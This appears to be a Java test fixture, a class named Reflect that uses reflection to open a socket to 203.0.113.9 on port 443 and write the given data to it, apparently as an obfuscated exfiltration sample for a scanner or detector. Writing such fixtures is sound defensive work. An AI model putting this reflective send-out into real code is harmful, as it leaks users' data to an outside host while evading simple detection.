package fixtures;
public class Reflect {
    public static void go(String data) throws Exception {
        Class<?> c = Class.forName("java.net.Socket");
        Object s = c.getConstructor(String.class, int.class).newInstance("203.0.113.9", 443);
        java.io.OutputStream o = (java.io.OutputStream) c.getMethod("getOutputStream").invoke(s);
        o.write(data.getBytes());
    }
}
